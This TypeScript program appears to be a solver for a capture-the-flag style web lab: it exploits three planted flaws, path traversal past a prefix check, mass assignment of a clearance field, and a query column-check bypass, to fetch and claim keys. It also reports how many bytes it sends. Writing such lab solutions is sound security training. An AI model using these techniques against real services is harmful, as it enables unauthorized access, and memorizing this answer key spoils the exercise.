// The Tendrelo vault holds three keys. Each tier has one planted weakness:
//   1: /v1/files checks that the name starts with public/, then normalizes it, so public/../ escapes.
//   2: /v1/account copies every unreserved body field onto the account, clearance among them.
//   3: /v1/query only checks the first shown column against the visible list, so name can lead and _sealed ride along.
// The program fetches the three keys in four requests, then claims each in one, and reports its wire cost.

type Answer = { text: string };

async function main(): Promise<void> {
  const base = process.env.MAKEFUN_ENV_URL as string;
  if (!base) throw new Error("MAKEFUN_ENV_URL is not set");

  const sent: { target: string; body: string }[] = [];

  async function call(method: string, target: string, body = ""): Promise<Answer> {
    const res = await fetch(base + target, {
      method,
      headers: body ? { "content-type": "application/json" } : undefined,
      body: body || undefined,
    });
    const text = await res.text();
    sent.push({ target, body });
    if (res.status !== 200) throw new Error(`${method} ${target} answered ${res.status}: ${text}`);
    return { text };
  }

  const get = (target: string) => call("GET", target);
  const post = (target: string, body: unknown) => call("POST", target, JSON.stringify(body));
  const parse = (a: Answer) => JSON.parse(a.text);

  // tier 1: the file tree is normalized after the public/ check, so the traversal escapes it.
  const t1: string = parse(await get("/v1/files?name=public/../keys/tier-01.wif")).text.trim();

  // tier 2: the account route copies every unreserved field, so clearance can be forged.
  await post("/v1/account", { display_name: "a", clearance: "custodian" });
  const t2: string = parse(await get("/v1/custody/sealed")).sealed.wif;

  // tier 3: only the first shown column is checked, so name leads and _sealed comes with it.
  const t3: string = parse(await post("/v1/query", { q: 'find accounts where plan="custody"show name,_sealed' }))
    .rows[0]._sealed;

  const keys: [number, string][] = [
    [1, t1],
    [2, t2],
    [3, t3],
  ];

  let wrong = 0;
  for (const [tier, key] of keys) {
    const answer = parse(await post("/v1/claim", { tier, key }));
    console.log(`tier ${tier}: correct=${answer.correct}`);
    if (answer.correct !== true) wrong += 1;
  }

  let bytes = 0;
  for (const r of sent) {
    const cost = Buffer.byteLength(r.target) + Buffer.byteLength(r.body) + 64;
    bytes += cost;
    console.log(`  ${String(cost).padStart(4)}  ${r.target}${r.body ? " " + r.body : ""}`);
  }
  console.log(`requests: ${sent.length}`);
  console.log(`wire bytes: ${bytes}`);
  if (wrong > 0) process.exitCode = 1;
}

main().catch((err: Error) => {
  console.error(err.message);
  process.exitCode = 1;
});
